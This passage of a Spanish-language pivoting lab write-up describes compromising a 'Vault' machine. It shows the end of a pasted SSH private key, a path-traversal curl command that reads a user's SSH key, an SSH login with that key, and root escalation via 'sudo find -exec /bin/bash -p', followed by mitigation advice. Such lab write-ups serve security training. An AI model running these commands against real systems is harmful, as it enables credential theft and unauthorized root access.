qf4WlO1HK9rm9gsHHx/boifwCe5ABBBHPo0C38Ketq+Vv/4J/Ny2mgruNe3i+vDfI6eFpo
mx4OPS/qRqRDPUjZAAAAGXZhdWx0YWRtaW5AdmF1bHRrZXkubG9jYWwB
-----END OPENSSH PRIVATE KEY-----
```

<h1 align="center">3.2 Explotación de Vault</h1>
Esta fué la consecución de pasos para ingresar a la máquina vault:

- Extraer la clave privada:
```bash
curl -s "http://172.25.3.30:9090/view.php?page=../../../../home/vaultadmin/.ssh/id_rsa" > vault_key
```

- Darle permisos a la clave privada
```
chmod 600 vault_key
```

- Ingresar a Vault:
```
ssh -i vault_key vaultadmin@172.25.3.30
```

![11](images/11.png)

<h1 align="center">3.3 Escalada de Privilegios en Vault</h1>

sudo -l nos reveló que el binario *find* era ejecutable como administrador sin contraseña:

```bash
Matching Defaults entries for vaultadmin on vault:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin, use_pty

User vaultadmin may run the following commands on vault:
    (ALL) NOPASSWD: /usr/bin/find
```

al revisar GTFObins.org nos da un comando, con una pequeña modificacion se logró ser superusuario:
![12](images/12.png)

```bash
sudo find . -exec /bin/bash -p \; -quit
```

![13](images/13.png)

Bandera de Vault:
```text
PivotLabs{l1g0l0_tr4nsp4r3nt_m4st3r_c0r3_p1v0t_2026}
```

![14](images/14.png)

![15](images/15.png)
*PD: El tiempo total no cuenta ya que la mayoria de mis labs no los hago en una sola sesión*

**Esquema completo de la cadena de pivoting**:
```mermaid
flowchart TD
    A[Kali] --> B["EDGE<br/>172.25.1.10 / 172.25.2.10<br/><b>RCE</b>: deserialización insegura de YAML (sync API)"]
    B --> C["PIVOT<br/>172.25.2.20 / 172.25.3.20<br/><b>Escalada</b>: SUID hijack (net_diag + PATH) → root"]
    C --> D["VAULT<br/>172.25.3.30<br/><b>LFI</b> (view.php) → SSH key vaultadmin<br/><b>Escalada</b>: sudo find -exec → root"]
```
----

<h1 align="center">Mitigaciones</h1> 

<h1 align="center">Writeup Pivoting (Edge / Pivot / Vault)</h1>

## Edge (172.25.1.10 / 172.25.2.10)

### 1. Token de autenticación en texto plano (`cluster.json`)

- Nunca almacenar secretos en archivos de configuración sin cifrar y con permisos abiertos.
- Usar un gestor de secretos (Vault, AWS Secrets Manager, variables de entorno inyectadas en tiempo de ejecución) en vez de archivos JSON planos.
- Restringir permisos del archivo a solo el usuario/servicio que lo necesita (`chmod 600`, propietario específico).
- Rotar el token periódicamente y tras cualquier incidente.

## Pivot — API de sincronización (172.25.2.20:8000)

### 2. Deserialización insegura de YAML (RCE)

- Usar siempre `yaml.safe_load()` en vez de `yaml.load()`. Esta es la causa raíz de toda la cadena de explotación posterior.
- Si se necesitan tipos complejos, usar un `SafeLoader` extendido explícitamente, nunca el loader por defecto o `yaml.UnsafeLoader`.
- Validar y limitar estrictamente el `Content-Type` aceptado; no permitir que el servidor reinterprete JSON como YAML de forma silenciosa.
- Aplicar principio de menor privilegio al proceso que corre la API (no debería tener permisos para ejecutar comandos del sistema ni acceder a otros usuarios).

### 3. Binario SUID vulnerable (`net_diag`) — secuestro de PATH

- Nunca usar `system()` o llamadas que dependan del `PATH` del usuario dentro de binarios SUID.
- Invocar siempre binarios con **ruta absoluta** (`/usr/bin/traceroute` en vez de `traceroute`).
- Evitar SUID en binarios personalizados siempre que sea posible; usar `sudo` con reglas específicas y auditable en su lugar.
- Revisar y limpiar la variable `PATH` dentro del propio binario antes de cualquier ejecución (`setenv("PATH", "/usr/bin:/bin", 1)`).

## Vault (172.25.3.30)

### 4. Local File Inclusion (`view.php?page=`)

- Nunca construir rutas de archivos a partir de entrada del usuario sin validar.
- Usar listas blancas explícitas de valores permitidos (`$allowed = ['status', 'about']`) en vez de concatenar directamente.
- Si se requiere flexibilidad, usar `basename()` y validar contra un directorio fijo, bloqueando `../` y rutas absolutas.
- Deshabilitar wrappers peligrosos de PHP (`allow_url_include = Off`, restringir `php://filter` donde no sea necesario).

### 5. Clave privada SSH accesible y sin passphrase

- Nunca dejar claves privadas legibles por el proceso web (permisos `600`, propietario correcto, fuera del `webroot`).
- Proteger toda clave privada con passphrase, incluso en servidores internos.
- Considerar autenticación por certificados de corta duración en vez de claves estáticas de larga duración.

### 6. `sudo` sin contraseña sobre `find` (escalada de privilegios)

- Nunca otorgar `NOPASSWD` sobre binarios con capacidad de ejecutar comandos arbitrarios (`find`, `vim`, `less`, `awk`, etc. — ver GTFOBins).
- Si se necesita `sudo` para una tarea específica, usar un script dedicado y minimalista, no el binario genérico completo.
- Auditar periódicamente `/etc/sudoers` y `sudo -l` de cada usuario contra la lista de GTFOBins.

## Transversales (toda la cadena)

- **Segmentación de red**: aunque exista conectividad entre Edge → Pivot → Vault, debería limitarse estrictamente a los puertos y protocolos necesarios (firewall/reglas de red), no acceso total entre segmentos.
- **Principio de menor privilegio**: ningún servicio debería correr con más permisos de los estrictamente necesarios (la API no necesitaba poder ejecutar `os.system`).
- **Monitoreo y logging**: un SIEM o alertas sobre ejecución de procesos inusuales (`bash -p`, conexiones salientes inesperadas desde un servicio web) habría detectado varias de estas fases en tiempo real.
